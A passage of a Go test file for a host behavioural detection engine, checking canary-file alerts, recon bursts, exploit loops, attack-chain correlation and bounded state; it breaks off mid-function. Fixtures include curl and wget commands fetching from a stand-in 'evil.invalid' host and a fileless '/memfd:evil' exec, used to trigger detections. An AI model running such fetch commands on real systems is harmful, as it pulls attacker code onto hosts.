	alerts = expiredEngine.ObserveRuntime("host-2", secondLater, nil, nil, atPast)
	if _, ok := alertByRule(alerts, RuleAgenticAttackChain); ok {
		t.Fatalf("expired contributor still chained: %+v", alerts)
	}
}

func TestBehavioralDelayedEventExpiryAndHistoricalCanary(t *testing.T) {
	base := time.Date(2026, 2, 1, 0, 0, 0, 0, time.UTC)
	canaries := NormalizeCanaryPaths([]string{"/etc/vulnfrog/canary"})

	engine := NewBehavioralEngine()
	ghost := behavioralFileOpen("ghost", 1000, "cat", "/etc/vulnfrog/canary", base)
	alerts := engine.ObserveRuntime("ghost", ghost, nil, canaries, base.Add(killChainWindow+time.Second))
	if len(alerts) != 1 || alerts[0].Match.RuleID != RuleCanaryAccess {
		t.Fatalf("stale canary alerts = %+v", alerts)
	}
	if alerts[0].Evidence["historical"] != true {
		t.Errorf("historical evidence = %#v", alerts[0].Evidence["historical"])
	}
	wantTS := base.UTC().Format(time.RFC3339Nano)
	if alerts[0].Evidence["event_timestamp"] != wantTS {
		t.Errorf("event_timestamp = %#v, want %q", alerts[0].Evidence["event_timestamp"], wantTS)
	}
	if !alerts[0].Event.Timestamp.Equal(base) {
		t.Errorf("historical event timestamp = %v, want %v", alerts[0].Event.Timestamp, base)
	}
	engine.mu.RLock()
	_, allocated := engine.hosts["ghost"]
	engine.mu.RUnlock()
	if allocated {
		t.Fatal("stale event allocated host behavior")
	}

	tx := engine.BeginRuntimeBatch(behavioralTestWorkspace, "ghost", base.Add(killChainWindow+time.Second))
	txAlerts := tx.ObserveRuntime(ghost, nil, canaries, base.Add(killChainWindow+time.Second))
	if len(txAlerts) != 1 || txAlerts[0].Match.RuleID != RuleCanaryAccess || tx.draft != nil {
		t.Fatalf("stale tx canary alerts=%+v draft=%v", txAlerts, tx.draft)
	}
	engine.mu.RLock()
	_, allocated = engine.hosts["ghost"]
	engine.mu.RUnlock()
	if allocated {
		t.Fatal("stale tx event allocated host behavior")
	}

	outOfOrder := NewBehavioralEngine()
	critical := models.RuntimeEvent{Kind: models.RuntimeKindExec, HostID: "host-1", Timestamp: base.Add(10 * time.Second), Comm: "evil", Exe: "/memfd:evil"}
	outOfOrder.ObserveRuntime("host-1", critical, nil, nil, critical.Timestamp)
	delayed := models.RuntimeEvent{Kind: models.RuntimeKindExec, HostID: "host-1", Timestamp: base.Add(5 * time.Second), Comm: "beacon", RuleID: RuleSuspiciousOutbound}
	ingest := base.Add(11 * time.Second)
	alerts = outOfOrder.ObserveRuntime("host-1", delayed, nil, nil, ingest)
	chain, ok := alertByRule(alerts, RuleAgenticAttackChain)
	if !ok {
		t.Fatalf("out of order delivery did not chain: %+v", alerts)
	}
	stages := behavioralStageNames(chain)
	if !stages[StageFilelessExec] || !stages[StageOutboundC2] {
		t.Errorf("out of order chain stages = %v", stages)
	}

	engine = NewBehavioralEngine()
	recent := base.Add(10 * time.Minute)
	for i, probe := range []string{"whoami", "id", "uname", "ip", "netstat", "ps"} {
		at := recent.Add(time.Duration(i) * time.Second)
		engine.ObserveRuntime("host-1", behavioralExec("host-1", 1000, probe, at), nil, canaries, at)
	}
	engine.mu.RLock()
	h := engine.hosts["host-1"]
	engine.mu.RUnlock()
	h.mu.Lock()
	beforePrune := h.lastPruneRef
	beforeCount := h.count
	beforeStages := len(h.stages)
	_, hadCanary := h.stages[StageCanaryAccess]
	h.mu.Unlock()
	staleTS := recent.Add(-6 * time.Minute)
	staleCanary := behavioralFileOpen("host-1", 1000, "cat", "/etc/vulnfrog/canary", staleTS)
	alerts = engine.ObserveRuntime("host-1", staleCanary, nil, canaries, recent.Add(time.Minute))
	if len(alerts) != 1 || alerts[0].Match.RuleID != RuleCanaryAccess {
		t.Fatalf("stale canary on live host alerts = %+v", alerts)
	}
	if _, ok := alerts[0].Evidence["historical"].(bool); !ok {
		t.Errorf("historical flag missing: %#v", alerts[0].Evidence)
	}
	h.mu.Lock()
	defer h.mu.Unlock()
	if !h.lastPruneRef.Equal(beforePrune) || h.count != beforeCount || len(h.stages) != beforeStages {
		t.Errorf("stale event mutated host state: prune=%v count=%d stages=%d", h.lastPruneRef, h.count, len(h.stages))
	}
	if _, ok := h.stages[StageCanaryAccess]; ok && !hadCanary {
		t.Error("stale canary stage was recorded")
	}
}

const behavioralTestWorkspace = "ws-test"

func TestBehavioralSummarySlowReconUnderSaturation(t *testing.T) {
	base := time.Date(2026, 2, 1, 0, 0, 0, 0, time.UTC)
	engine := NewBehavioralEngine()
	probes := []string{"whoami", "uname", "ip", "netstat", "find", "crontab", "arp", "lsblk"}
	var alerts []BehavioralAlert
	for i, probe := range probes {
		at := base.Add(time.Duration(i) * 20 * time.Second)
		alerts = append(alerts, engine.ObserveRuntime("host-1", behavioralExec("host-1", 1000, probe, at), nil, nil, at)...)
		for n := 0; n < 600; n++ {
			sat := at.Add(time.Duration(n) * 25 * time.Millisecond)
			alerts = append(alerts, engine.ObserveRuntime("host-1", behavioralExec("host-1", 1000, "whoami", sat), nil, nil, sat)...)
		}
	}
	var summary *BehavioralAlert
	for i := range alerts {
		if alerts[i].Match.RuleID == RuleAgenticReconBurst {
			if alerts[i].Evidence["tracking_mode"] == "summary_5m" {
				summary = &alerts[i]
			} else if alerts[i].Evidence["window_seconds"] == 30 {
				t.Fatalf("unexpected 30s recon alert under saturation: %+v", alerts[i])
			}
		}
	}
	if summary == nil {
		t.Fatalf("5m summary recon alert missing: %+v", alerts)
	}
	if summary.Evidence["window_seconds"] != 300 || summary.Evidence["tracking_mode"] != "summary_5m" || summary.Evidence["workload"] != "host" {
		t.Errorf("summary evidence = %#v", summary.Evidence)
	}
	distinct, _ := summary.Evidence["distinct_probes"].([]string)
	if len(distinct) < len(probes) {
		t.Errorf("distinct probes = %v", distinct)
	}
	engine.mu.RLock()
	h := engine.hosts["host-1"]
	engine.mu.RUnlock()
	h.mu.Lock()
	count, capLen := h.count, len(h.events)
	h.mu.Unlock()
	if count != maxEventsPerHost || capLen != maxEventsPerHost {
		t.Errorf("ring count=%d cap=%d, want %d", count, capLen, maxEventsPerHost)
	}
}

func TestBehavioralSummarySlowExploitUnderSaturation(t *testing.T) {
	base := time.Date(2026, 2, 1, 0, 0, 0, 0, time.UTC)
	engine := NewBehavioralEngine()
	tools := []string{"curl", "wget", "python3"}
	var alerts []BehavioralAlert
	for i := 0; i < 12; i++ {
		at := base.Add(time.Duration(i) * 24 * time.Second)
		tool := tools[i%len(tools)]
		evt := behavioralExec("host-1", 1000, tool, at)
		switch tool {
		case "curl":
			evt.Args = "curl http://evil.invalid/x"
		case "wget":
			evt.Args = "wget http://evil.invalid/x"
		default:
			evt.Args = "python3 -c 'print(1)'"
		}
		alerts = append(alerts, engine.ObserveRuntime("host-1", evt, nil, nil, at)...)
		for n := 0; n < 600; n++ {
			sat := at.Add(time.Duration(n) * 25 * time.Millisecond)
			alerts = append(alerts, engine.ObserveRuntime("host-1", behavioralExec("host-1", 1000, "id", sat), nil, nil, sat)...)
		}
	}
	var summary *BehavioralAlert
	for i := range alerts {
		if alerts[i].Match.RuleID == RuleAgenticExploitLoop {
			if alerts[i].Evidence["tracking_mode"] == "summary_5m" {
				summary = &alerts[i]
				break
			}
			if alerts[i].Evidence["window_seconds"] == 30 {
				t.Fatalf("unexpected 30s exploit alert under saturation: %+v", alerts[i])
			}
		}
	}
	if summary == nil {
		t.Fatalf("5m summary exploit alert missing: %+v", alerts)
	}
	if summary.Evidence["window_seconds"] != 300 || summary.Evidence["tracking_mode"] != "summary_5m" || summary.Evidence["workload"] != "host" {
		t.Errorf("summary evidence = %#v", summary.Evidence)
	}
	if count, _ := summary.Evidence["event_count"].(int); count != summaryExploitCountMin {
		t.Errorf("event_count = %#v, want %d", summary.Evidence["event_count"], summaryExploitCountMin)
	}
	toolsEvidence, _ := summary.Evidence["tools"].([]string)
	if len(toolsEvidence) < summaryExploitDistinctMin {
		t.Errorf("tools = %v", toolsEvidence)
	}
}

func TestBehavioralSummaryWorkloadIsolation(t *testing.T) {
	base := time.Date(2026, 2, 1, 0, 0, 0, 0, time.UTC)
	engine := NewBehavioralEngine()
	probes := []string{"whoami", "uname", "ip", "netstat", "find", "crontab", "arp", "lsblk"}
	var aAlerts []BehavioralAlert
	for i, probe := range probes {
		at := base.Add(time.Duration(i) * 20 * time.Second)
		evt := behavioralExec("host-1", 1000, probe, at)
		evt.ContainerID = "ctrA"
		aAlerts = append(aAlerts, engine.ObserveRuntime("host-1", evt, nil, nil, at)...)
	}
	var aSummary *BehavioralAlert
	for i := range aAlerts {
		if aAlerts[i].Match.RuleID == RuleAgenticReconBurst && aAlerts[i].Evidence["tracking_mode"] == "summary_5m" {
			aSummary = &aAlerts[i]
		}
	}
	if aSummary == nil {
		t.Fatalf("workload A summary missing: %+v", aAlerts)
	}
	if aSummary.Evidence["workload"] != "ctrA" {
		t.Errorf("workload evidence = %#v", aSummary.Evidence["workload"])
	}

	suppressProbes := []string{"whoami", "id", "uname", "ip", "netstat", "ps"}
	var aBurst []BehavioralAlert
	for i, probe := range suppressProbes {
		at := base.Add(141*time.Second + time.Duration(i)*time.Second)
		evt := behavioralExec("host-1", 1000, probe, at)
		evt.ContainerID = "ctrA"
		aBurst = append(aBurst, engine.ObserveRuntime("host-1", evt, nil, nil, at)...)
	}
	for _, alert := range aBurst {
		if alert.Match.RuleID == RuleAgenticReconBurst {
			t.Fatalf("workload A burst not suppressed after summary: %+v", alert)
		}
	}

	var bAlerts []BehavioralAlert
	for i, probe := range suppressProbes {
		at := base.Add(147*time.Second + time.Duration(i)*time.Second)
		evt := behavioralExec("host-1", 1000, probe, at)
		evt.ContainerID = "ctrB"
		bAlerts = append(bAlerts, engine.ObserveRuntime("host-1", evt, nil, nil, at)...)
	}
	var bBurst *BehavioralAlert
	for i := range bAlerts {
		if bAlerts[i].Match.RuleID == RuleAgenticReconBurst && bAlerts[i].Evidence["window_seconds"] == 30 {
			bBurst = &bAlerts[i]
		}
	}
	if bBurst == nil {
		t.Fatalf("workload B independent burst suppressed: %+v", bAlerts)
	}
	if bBurst.Event.ContainerID != "ctrB" {
		t.Errorf("workload B burst event container = %q", bBurst.Event.ContainerID)
	}

	bEngine := NewBehavioralEngine()
	var bSummaryAlerts []BehavioralAlert
	for i, probe := range probes {
		at := base.Add(200*time.Second + time.Duration(i)*20*time.Second)
		evt := behavioralExec("host-1", 1000, probe, at)
		evt.ContainerID = "ctrB"
		bSummaryAlerts = append(bSummaryAlerts, bEngine.ObserveRuntime("host-1", evt, nil, nil, at)...)
	}
	var bSummary *BehavioralAlert
	for i := range bSummaryAlerts {
		if bSummaryAlerts[i].Match.RuleID == RuleAgenticReconBurst && bSummaryAlerts[i].Evidence["tracking_mode"] == "summary_5m" {
			bSummary = &bSummaryAlerts[i]
		}
	}
	if bSummary == nil || bSummary.Evidence["workload"] != "ctrB" {
		t.Fatalf("workload B independent summary missing: %+v", bSummaryAlerts)
	}
}

func TestBehavioralSummaryTargetCapAndMixedExpiry(t *testing.T) {
	base := time.Date(2026, 2, 1, 0, 0, 0, 0, time.UTC)
	engine := NewBehavioralEngine()
	events := []struct {
		comm string
		args string
	}{
		{"python3", "python3 /home/u/s1.py"},
		{"bash", "bash /home/u/s2.sh"},
		{"perl", "perl /home/u/s3.pl"},
		{"python3", "python3 /home/u/s4.py"},
		{"bash", "bash /home/u/s5.sh"},
	}
	var alerts []BehavioralAlert
	for i := 0; i < summaryExploitCountMin; i++ {
		at := base.Add(time.Duration(i) * 24 * time.Second)
		spec := events[i%len(events)]
		evt := behavioralExec("host-1", 1000, spec.comm, at)
		evt.Args = spec.args
		alerts = append(alerts, engine.ObserveRuntime("host-1", evt, nil, nil, at)...)
	}
	var summary *BehavioralAlert
	for i := range alerts {
		if alerts[i].Match.RuleID == RuleAgenticExploitLoop && alerts[i].Evidence["tracking_mode"] == "summary_5m" {
			summary = &alerts[i]
		}
	}
	if summary == nil {
		t.Fatalf("summary exploit alert missing: %+v", alerts)
	}
	engine.mu.RLock()
	h := engine.hosts["host-1"]
	engine.mu.RUnlock()
	h.mu.Lock()
	sess := h.summaries[behaviorSessionKey{workload: "host", uid: 1000}]
	if sess == nil {
		h.mu.Unlock()
		t.Fatal("summary session missing")
	}
	targetCount := len(sess.exploitTargets)
	mixedAt := sess.exploitMixedAt
	timeCount := len(sess.exploitTimes)
	h.mu.Unlock()
	if targetCount > maxSummaryTargetsTracked || targetCount == 0 {
		t.Fatalf("target count = %d", targetCount)
	}
	if mixedAt.IsZero() {
		t.Fatal("displaced target did not set mixed timestamp")
	}
	if timeCount != summaryExploitCountMin {
		t.Fatalf("exploit times = %d, want %d", timeCount, summaryExploitCountMin)
	}
	nextAt := mixedAt.Add(summaryWindow + time.Second)
	next := behavioralExec("host-1", 1000, "python3", nextAt)
	next.Args = "python3 /home/u/s4.py"
	engine.ObserveRuntime("host-1", next, nil, nil, nextAt)
	h.mu.Lock()
	defer h.mu.Unlock()
	if !sess.exploitMixedAt.IsZero() {
		t.Errorf("mixed timestamp did not expire: %v", sess.exploitMixedAt)
	}
	if len(sess.exploitTargets) > maxSummaryTargetsTracked {
		t.Errorf("target cap exceeded: %d", len(sess.exploitTargets))
	}
}

func TestBehavioralSummarySessionEvictionDeterministic(t *testing.T) {
	base := time.Date(2026, 2, 1, 0, 0, 0, 0, time.UTC)
	engine := NewBehavioralEngine()
	order := make([]int, 0, maxSummarySessionsPerHost)
	for i := maxSummarySessionsPerHost - 1; i >= 0; i-- {
		order = append(order, i)
	}
	for _, idx := range order {
		evt := behavioralExec("host-1", 1000, "whoami", base)
		evt.ContainerID = fmt.Sprintf("w-%03d", idx)
		if alerts := engine.ObserveRuntime("host-1", evt, nil, nil, base); len(alerts) != 0 {
			t.Fatalf("unexpected alert: %+v", alerts)
		}
	}
	last := behavioralExec("host-1", 1000, "whoami", base)
	last.ContainerID = fmt.Sprintf("w-%03d", maxSummarySessionsPerHost)
	engine.ObserveRuntime("host-1", last, nil, nil, base)

	if got := engine.SummaryEvictions(); got != 1 {
		t.Fatalf("SummaryEvictions = %d, want 1", got)
	}
	engine.mu.RLock()
	h := engine.hosts["host-1"]
	engine.mu.RUnlock()
	h.mu.Lock()
	if len(h.summaries) != maxSummarySessionsPerHost {
		t.Errorf("sessions = %d, want %d", len(h.summaries), maxSummarySessionsPerHost)
	}
	_, hasFirst := h.summaries[behaviorSessionKey{workload: "w-000", uid: 1000}]
	_, hasLast := h.summaries[behaviorSessionKey{workload: fmt.Sprintf("w-%03d", maxSummarySessionsPerHost), uid: 1000}]
	h.mu.Unlock()
	if hasFirst {
		t.Error("deterministic victim w-000 was not evicted")
	}
	if !hasLast {
		t.Error("new session missing")
	}

	next := behavioralExec("host-1", 1000, "whoami", base)
	next.ContainerID = fmt.Sprintf("w-%03d", maxSummarySessionsPerHost+1)
	engine.ObserveRuntime("host-1", next, nil, nil, base)
	if got := engine.SummaryEvictions(); got != 2 {
		t.Fatalf("SummaryEvictions = %d, want 2", got)
	}
	h.mu.Lock()
	_, hasSecond := h.summaries[behaviorSessionKey{workload: "w-001", uid: 1000}]
	h.mu.Unlock()
	if hasSecond {
		t.Error("second deterministic victim w-001 was not evicted")
	}
}

func TestBehavioralSummaryCrossWindowDedup(t *testing.T) {
	base := time.Date(2026, 2, 1, 0, 0, 0, 0, time.UTC)

	t.Run("30s burst then 5m suppressed", func(t *testing.T) {
		engine := NewBehavioralEngine()
		probes := []string{"whoami", "id", "uname", "ip", "netstat", "find", "crontab", "arp"}
		var alerts []BehavioralAlert
		for i, probe := range probes {
			at := base.Add(time.Duration(i) * time.Second)
			alerts = append(alerts, engine.ObserveRuntime("host-1", behavioralExec("host-1", 1000, probe, at), nil, nil, at)...)
		}
		var burst *BehavioralAlert
		for i := range alerts {
			if alerts[i].Match.RuleID == RuleAgenticReconBurst && alerts[i].Evidence["window_seconds"] == 30 {
				burst = &alerts[i]
			}
			if alerts[i].Match.RuleID == RuleAgenticReconBurst && alerts[i].Evidence["tracking_mode"] == "summary_5m" {
				t.Fatalf("summary fired during burst cooldown: %+v", alerts[i])
			}
		}
		if burst == nil {
			t.Fatalf("30s burst missing: %+v", alerts)
		}
	})

	t.Run("5m summary then 30s suppressed until expiry", func(t *testing.T) {
		engine := NewBehavioralEngine()
		probes := []string{"whoami", "uname", "ip", "netstat", "find", "crontab", "arp", "lsblk"}
		var alerts []BehavioralAlert
		summaryAt := base
		for i, probe := range probes {
			at := base.Add(time.Duration(i) * 20 * time.Second)
			summaryAt = at
			alerts = append(alerts, engine.ObserveRuntime("host-1", behavioralExec("host-1", 1000, probe, at), nil, nil, at)...)
		}
		var summary *BehavioralAlert
		for i := range alerts {
			if alerts[i].Match.RuleID == RuleAgenticReconBurst && alerts[i].Evidence["tracking_mode"] == "summary_5m" {
				summary = &alerts[i]
			}
		}
		if summary == nil {
			t.Fatalf("summary alert missing: %+v", alerts)
		}
		burstProbes := []string{"whoami", "id", "uname", "ip", "netstat", "ps"}
		var suppressed []BehavioralAlert
		for i, probe := range burstProbes {
			at := summaryAt.Add(time.Duration(i+1) * time.Second)
			suppressed = append(suppressed, engine.ObserveRuntime("host-1", behavioralExec("host-1", 1000, probe, at), nil, nil, at)...)
		}
		for _, alert := range suppressed {
			if alert.Match.RuleID == RuleAgenticReconBurst {
				t.Fatalf("30s burst fired inside 30s suppress window: %+v", alert)
			}
		}
		var after []BehavioralAlert
		for i, probe := range burstProbes {
			at := summaryAt.Add(31*time.Second + time.Duration(i)*time.Second)
			after = append(after, engine.ObserveRuntime("host-1", behavioralExec("host-1", 1000, probe, at), nil, nil, at)...)
		}
		foundBurst := false
		for _, alert := range after {
			if alert.Match.RuleID == RuleAgenticReconBurst && alert.Evidence["window_seconds"] == 30 {
				foundBurst = true
			}
			if alert.Match.RuleID == RuleAgenticReconBurst && alert.Evidence["tracking_mode"] == "summary_5m" {
				t.Fatalf("summary re-fired inside five minute cooldown: %+v", alert)
			}
		}
		if !foundBurst {
			t.Fatalf("30s burst did not resume after suppress expiry: %+v", after)
		}
	})

	t.Run("exploit 30s burst then 5m suppressed", func(t *testing.T) {
		engine := NewBehavioralEngine()
		tools := []string{"curl", "wget", "python3"}
		var alerts []BehavioralAlert
		for i := 0; i < summaryExploitCountMin; i++ {
			at := base.Add(time.Duration(i) * time.Second)
			tool := tools[i%len(tools)]
			evt := behavioralExec("host-1", 1000, tool, at)
			switch tool {
			case "curl":
				evt.Args = "curl http://evil.invalid/x"
			case "wget":
				evt.Args = "wget http://evil.invalid/x"
			default:
				evt.Args = "python3 -c 'print(1)'"
			}
			alerts = append(alerts, engine.ObserveRuntime("host-1", evt, nil, nil, at)...)
		}
		burst := false
		for _, alert := range alerts {
			if alert.Match.RuleID == RuleAgenticExploitLoop && alert.Evidence["window_seconds"] == 30 {
				burst = true
			}
			if alert.Match.RuleID == RuleAgenticExploitLoop && alert.Evidence["tracking_mode"] == "summary_5m" {
				t.Fatalf("exploit summary fired during burst cooldown: %+v", alert)
			}
		}
		if !burst {
			t.Fatalf("exploit 30s burst missing: %+v", alerts)
		}
	})

	t.Run("exploit 5m summary then 30s suppressed until expiry", func(t *testing.T) {
		engine := NewBehavioralEngine()
		tools := []string{"curl", "wget", "python3"}
		var alerts []BehavioralAlert
		summaryAt := base
		for i := 0; i < summaryExploitCountMin; i++ {
			at := base.Add(time.Duration(i) * 24 * time.Second)
			tool := tools[i%len(tools)]
			evt := behavioralExec("host-1", 1000, tool, at)
			switch tool {
			case "curl":
				evt.Args = "curl http://evil.invalid/x"
			case "wget":
				evt.Args = "wget http://evil.invalid/x"
			default:
				evt.Args = "python3 -c 'print(1)'"
			}
			summaryAt = at
			alerts = append(alerts, engine.ObserveRuntime("host-1", evt, nil, nil, at)...)
		}
		foundSummary := false
		for _, alert := range alerts {
			if alert.Match.RuleID == RuleAgenticExploitLoop && alert.Evidence["tracking_mode"] == "summary_5m" {
				foundSummary = true
			}
		}
		if !foundSummary {
			t.Fatalf("exploit summary missing: %+v", alerts)
		}
		var suppressed []BehavioralAlert
		for i := 0; i < 8; i++ {
			at := summaryAt.Add(time.Duration(i+1) * time.Second)
			evt := behavioralExec("host-1", 1000, "curl", at)
			evt.Args = "curl http://evil.invalid/x"
			suppressed = append(suppressed, engine.ObserveRuntime("host-1", evt, nil, nil, at)...)
		}
		for _, alert := range suppressed {
			if alert.Match.RuleID == RuleAgenticExploitLoop {
				t.Fatalf("exploit 30s burst fired inside suppress window: %+v", alert)
			}
		}
		var after []BehavioralAlert
		for i := 0; i < 8; i++ {
			at := summaryAt.Add(31*time.Second + time.Duration(i)*time.Second)
			evt := behavioralExec("host-1", 1000, "curl", at)
			evt.Args = "curl http://evil.invalid/x"
			after = append(after, engine.ObserveRuntime("host-1", evt, nil, nil, at)...)
		}
		foundBurst := false
		for _, alert := range after {
			if alert.Match.RuleID == RuleAgenticExploitLoop && alert.Evidence["window_seconds"] == 30 {
				foundBurst = true
			}
		}
		if !foundBurst {
			t.Fatalf("exploit 30s burst did not resume: %+v", after)
		}
	})
}

func TestBehavioralSummaryRejectsOutOfWindowEvent(t *testing.T) {
	base := time.Date(2026, 2, 1, 0, 0, 0, 0, time.UTC)
	engine := NewBehavioralEngine()
	tools := []string{"curl", "wget", "python3"}
	argsByTool := map[string]string{
		"curl":    "curl http://evil.invalid/x",
		"wget":    "wget http://evil.invalid/x",
		"python3": "python3 -c 'print(1)'",
	}
	step := 24 * time.Second
	validCount := summaryExploitCountMin - 1
	for i := 0; i < validCount; i++ {
		at := base.Add(time.Duration(i) * step)
		tool := tools[i%len(tools)]
		evt := behavioralExec("host-1", 1000, tool, at)
		evt.Args = argsByTool[tool]
		for _, alert := range engine.ObserveRuntime("host-1", evt, nil, nil, at) {
			if alert.Match.RuleID == RuleAgenticExploitLoop && alert.Evidence["tracking_mode"] == "summary_5m" {
				t.Fatalf("summary fired before minimum observations: %+v", alert)
			}
		}
	}
	lastPrune := base.Add(time.Duration(validCount-1) * step)
	ingest := base.Add(2 * step)
	outTS := lastPrune.Add(-summaryWindow - 30*time.Second)
	if outTS.Before(ingest.Add(-killChainWindow)) {
		t.Fatal("test setup out-of-window event rejected as expired")
	}
	if !outTS.Before(lastPrune.Add(-summaryWindow)) {
		t.Fatal("test setup event is not out of the summary window")
	}
	outEvt := behavioralExec("host-1", 1000, "perl", outTS)
	outEvt.Args = "perl /tmp/out.pl"
	for _, alert := range engine.ObserveRuntime("host-1", outEvt, nil, nil, ingest) {
		if alert.Match.RuleID == RuleAgenticExploitLoop {
			t.Fatalf("out-of-window observation emitted exploit alert: %+v", alert)
		}
	}
	engine.mu.RLock()
	h := engine.hosts["host-1"]
	engine.mu.RUnlock()
	h.mu.Lock()
	sess := h.summaries[behaviorSessionKey{workload: "host", uid: 1000}]
	timesLen, labelCount, hasPerl := 0, 0, false
	if sess != nil {
		timesLen = len(sess.exploitTimes)
		labelCount = len(sess.exploitLabels)
		_, hasPerl = sess.exploitLabels["perl"]
	}
	h.mu.Unlock()
	if timesLen != validCount || labelCount != len(tools) || hasPerl {
		t.Fatalf("out-of-window event mutated summary state: times=%d labels=%d hasPerl=%v", timesLen, labelCount, hasPerl)
	}
}

func TestBehavioralRetainedStringsBounded(t *testing.T) {
	base := time.Date(2026, 2, 1, 0, 0, 0, 0, time.UTC)
	engine := NewBehavioralEngine()
	huge := func(prefix string) string { return prefix + strings.Repeat("x", 5000) }
	longContainer := huge("ctr-")
	probe := behavioralExec("host-bounds", 1000, "whoami", base)
	probe.ContainerID = longContainer
	engine.ObserveRuntime("host-bounds", probe, nil, nil, base)
	engine.mu.RLock()
	h := engine.hosts["host-bounds"]
	engine.mu.RUnlock()
	if h == nil {
		t.Fatal("host missing after probe observation")
	}
	h.mu.Lock()
	wantWorkload := boundedIdentityKey(longContainer, maxSummaryWorkloadBytes)
	for key := range h.summaries {
		if len(key.workload) > maxSummaryWorkloadBytes {
			h.mu.Unlock()
			t.Fatalf("summary workload key length = %d, want <= %d", len(key.workload), maxSummaryWorkloadBytes)
		}
	}
	_, hasBoundSummary := h.summaries[behaviorSessionKey{workload: wantWorkload, uid: 1000}]
	h.mu.Unlock()
	if !hasBoundSummary || len(wantWorkload) != maxSummaryWorkloadBytes {
		t.Fatalf("bounded summary workload key missing: %q", wantWorkload)
	}

	stageEvt := behavioralExec("host-bounds", 1000, huge("comm-"), base.Add(time.Second))
	stageEvt.RuleID = RulePreloadPersistence
	stageEvt.Args = huge("args-")
	stageEvt.Exe = huge("exe-")
	stageEvt.FilePath = huge("path-")
	stageEvt.ContainerID = huge("ctr-")
	stageEvt.DestIP = huge("ip-")
	stageEvt.SensorMode = huge("mode-")
	engine.ObserveRuntime("host-bounds", stageEvt, nil, nil, stageEvt.Timestamp)
	h.mu.Lock()
	storedDetail := h.stages[StagePersistence].detail
	h.mu.Unlock()
	if len(storedDetail) != maxStageDetailBytes || !utf8.ValidString(storedDetail) {
		t.Fatalf("stored stage detail len=%d valid=%v", len(storedDetail), utf8.ValidString(storedDetail))
	}
	if storedDetail != truncateUTF8(stageEvt.Comm, maxStageDetailBytes) {
		t.Fatalf("stored stage detail = %q, want truncated Comm", storedDetail)
	}

	second := models.RuntimeEvent{
		Kind:        models.RuntimeKindExec,
		HostID:      "host-bounds",
		UID:         1000,
		Timestamp:   base.Add(2 * time.Second),
		RuleID:      RuleSuspiciousOutbound,
		Comm:        huge("comm2-"),
		Exe:         huge("exe2-"),
		Args:        huge("args2-"),
		FilePath:    huge("path2-"),
		ContainerID: huge("ctr2-"),
		DestIP:      huge("ip2-"),
		SensorMode:  huge("mode2-"),
	}
	var chain *BehavioralAlert
	for _, alert := range engine.ObserveRuntime("host-bounds", second, nil, nil, second.Timestamp) {
		if alert.Match.RuleID == RuleAgenticAttackChain {
			alertCopy := alert
			chain = &alertCopy
		}
	}
	if chain == nil {
		t.Fatal("expected chain alert with bounded synthetic event")
	}
	if len(chain.Event.Args) != maxSyntheticLongBytes || chain.Event.Args != truncateUTF8(second.Args, maxSyntheticLongBytes) {
		t.Fatalf("synthetic Args len = %d", len(chain.Event.Args))
	}
	if len(chain.Event.Exe) != maxSyntheticLongBytes || chain.Event.Exe != truncateUTF8(second.Exe, maxSyntheticLongBytes) {
		t.Fatalf("synthetic Exe len = %d", len(chain.Event.Exe))
	}
	if len(chain.Event.FilePath) != maxSyntheticLongBytes || chain.Event.FilePath != truncateUTF8(second.FilePath, maxSyntheticLongBytes) {
		t.Fatalf("synthetic FilePath len = %d", len(chain.Event.FilePath))
	}
	if len(chain.Event.Comm) != maxSyntheticShortBytes || chain.Event.Comm != truncateUTF8(second.Comm, maxSyntheticShortBytes) {
		t.Fatalf("synthetic Comm len = %d", len(chain.Event.Comm))
	}
	if len(chain.Event.ContainerID) != maxSyntheticShortBytes || chain.Event.ContainerID != truncateUTF8(second.ContainerID, maxSyntheticShortBytes) {
		t.Fatalf("synthetic ContainerID len = %d", len(chain.Event.ContainerID))
	}
	if len(chain.Event.DestIP) != maxSyntheticShortBytes || chain.Event.DestIP != truncateUTF8(second.DestIP, maxSyntheticShortBytes) {
		t.Fatalf("synthetic DestIP len = %d", len(chain.Event.DestIP))
	}
	if len(chain.Event.SensorMode) != maxSyntheticShortBytes || chain.Event.SensorMode != truncateUTF8(second.SensorMode, maxSyntheticShortBytes) {
		t.Fatalf("synthetic SensorMode len = %d", len(chain.Event.SensorMode))
	}
	if !utf8.ValidString(chain.Event.Args) || !utf8.ValidString(chain.Event.Comm) {
		t.Fatal("synthetic event strings are not valid UTF-8")
	}

	targetEngine := NewBehavioralEngine()
	targetArgs := "python3 /" + strings.Repeat("s", 400) + ".py"
	targetEvt := behavioralExec("host-target", 1000, "python3", base)
	targetEvt.Args = targetArgs
	targetEngine.ObserveRuntime("host-target", targetEvt, nil, nil, base)
	targetEngine.mu.RLock()
	th := targetEngine.hosts["host-target"]
	targetEngine.mu.RUnlock()
	if th == nil {
		t.Fatal("target host missing")
	}
	th.mu.Lock()
	storedTarget := ""
	if th.count > 0 {
		storedTarget = th.events[th.head].target
	}
	var targetKeys []string
	if sess := th.summaries[behaviorSessionKey{workload: "host", uid: 1000}]; sess != nil {
		for key := range sess.exploitTargets {
			targetKeys = append(targetKeys, key)
		}
	}
	th.mu.Unlock()
	if len(storedTarget) != maxWindowTargetBytes || !utf8.ValidString(storedTarget) {
		t.Fatalf("window target len=%d valid=%v", len(storedTarget), utf8.ValidString(storedTarget))
	}
	for _, key := range targetKeys {
		if len(key) > maxWindowTargetBytes {
			t.Fatalf("exploit target key length = %d", len(key))
		}
	}
	if got := canaryDetail(huge("canary-"), "fallback"); len(got) != maxStageDetailBytes || !utf8.ValidString(got) {
		t.Fatalf("canaryDetail len=%d", len(got))
	}
	if got := boundedOwnedString(strings.Repeat("é", 100), 5); len(got) > 5 || !utf8.ValidString(got) || len(got) != 4 {
		t.Fatalf("multibyte bounded string len=%d valid=%v", len(got), utf8.ValidString(got))
	}
}

func TestBehavioralDedupBoundedFIFOAndScopeSweep(t *testing.T) {
	base := time.Date(2026, 2, 1, 0, 0, 0, 0, time.UTC)
	engine := NewBehavioralEngine()
	scope := scopedHostKey("ws", "host-dedup")
	add := func(id string, at time.Time) {
		engine.mu.Lock()
		engine.addDedupLocked(scope, id, at)
		engine.mu.Unlock()
	}
	totalFirst := maxDedupIDsPerHost + 2000
	for i := 0; i < totalFirst; i++ {
		add(fmt.Sprintf("a-%05d", i), base)
	}
	engine.mu.Lock()
	dh := engine.dedup[scope]
	if dh == nil {
		engine.mu.Unlock()
		t.Fatal("dedup scope missing after sustained inserts")
	}
	entriesLen, orderLen := len(dh.entries), len(dh.order)
	_, hasFirst := dh.entries["a-00000"]
	_, hasLast := dh.entries[fmt.Sprintf("a-%05d", totalFirst-1)]
